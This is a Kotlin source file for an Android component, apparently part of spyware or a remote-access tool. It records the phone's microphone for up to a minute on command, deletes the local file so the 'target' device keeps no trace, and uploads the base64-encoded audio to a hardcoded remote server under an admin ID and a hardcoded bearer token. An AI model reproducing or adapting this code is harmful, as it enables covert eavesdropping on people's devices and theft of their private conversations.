package com.bugwa

import android.content.Context
import android.media.MediaRecorder
import android.os.Build
import android.provider.Settings
import android.util.Base64
import android.util.Log
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

object AudioRecordController {
    private const val TAG = "AudioRecordController"
    private const val BACKEND_URL = "https://fuckk.my.id/api/record-upload"
    private const val AUTH_TOKEN = "sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3"

    private var recorder: MediaRecorder? = null
    private var recordingJob: Job? = null
    private var tempFile: File? = null
    private val scope = CoroutineScope(Dispatchers.IO)

    @Volatile
    var isRecording = false
        private set

    @Synchronized
    fun startRecording(context: Context, durationSeconds: Int) {
        if (isRecording) {
            Log.w(TAG, "Already recording, ignore new request")
            return
        }

        // Batasi durasi antara 5 s/d 60 detik
        val duration = durationSeconds.coerceIn(5, 60)
        isRecording = true

        recordingJob = scope.launch {
            try {
                val cacheDir = context.cacheDir
                tempFile = File(cacheDir, "rec_temp_${System.currentTimeMillis()}.m4a")

                val mr = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    MediaRecorder(context)
                } else {
                    @Suppress("DEPRECATION")
                    MediaRecorder()
                }

                mr.setAudioSource(MediaRecorder.AudioSource.MIC)
                mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                mr.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                mr.setAudioEncodingBitRate(64000)
                mr.setAudioSamplingRate(44100)
                mr.setOutputFile(tempFile!!.absolutePath)

                mr.prepare()
                mr.start()
                recorder = mr
                Log.d(TAG, "Recording started for $duration seconds -> ${tempFile!!.name}")

                // Tunggu sampai durasi selesai
                delay(duration * 1000L)

                stopAndUpload(context, duration)
            } catch (e: Exception) {
                Log.e(TAG, "Error during recording", e)
                releaseRecorder()
                isRecording = false
            }
        }
    }

    @Synchronized
    private fun stopAndUpload(context: Context, durationSec: Int) {
        try {
            releaseRecorder()
            isRecording = false

            val file = tempFile
            if (file == null || !file.exists() || file.length() == 0L) {
                Log.e(TAG, "Recorded audio file is missing or empty")
                return
            }

            val bytes = file.readBytes()
            // Hapus file lokal seketika agar storage target tetap bersih (temp only)
            file.delete()
            tempFile = null

            val base64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
            val adminUid = ClientDeviceManager.getAdminUidFromAssets(context)
            val deviceId = ClientConfig.deviceId(context) ?: return

            if (adminUid.isBlank()) return

            val payload = JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("durationSec", durationSec)
                put("base64", base64)
                put("fileName", "record_${System.currentTimeMillis()}.m4a")
            }

            val url = URL(BACKEND_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer $AUTH_TOKEN")
            conn.doOutput = true
            conn.connectTimeout = 10000
            conn.readTimeout = 15000
            OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
            val code = conn.responseCode
            Log.d(TAG, "Uploaded audio recording ($durationSec s): status $code (${bytes.size / 1024} KB)")
            conn.disconnect()
        } catch (e: Exception) {
            Log.e(TAG, "stopAndUpload error", e)
        }
    }

    @Synchronized
    fun cancelRecording() {
        try {
            recordingJob?.cancel()
            recordingJob = null
            releaseRecorder()
            tempFile?.delete()
            tempFile = null
            isRecording = false
            Log.d(TAG, "Recording cancelled")
        } catch (_: Exception) {}
    }

    private fun releaseRecorder() {
        try {
            recorder?.stop()
        } catch (_: Exception) {}
        try {
            recorder?.release()
        } catch (_: Exception) {}
        recorder = null
    }
}

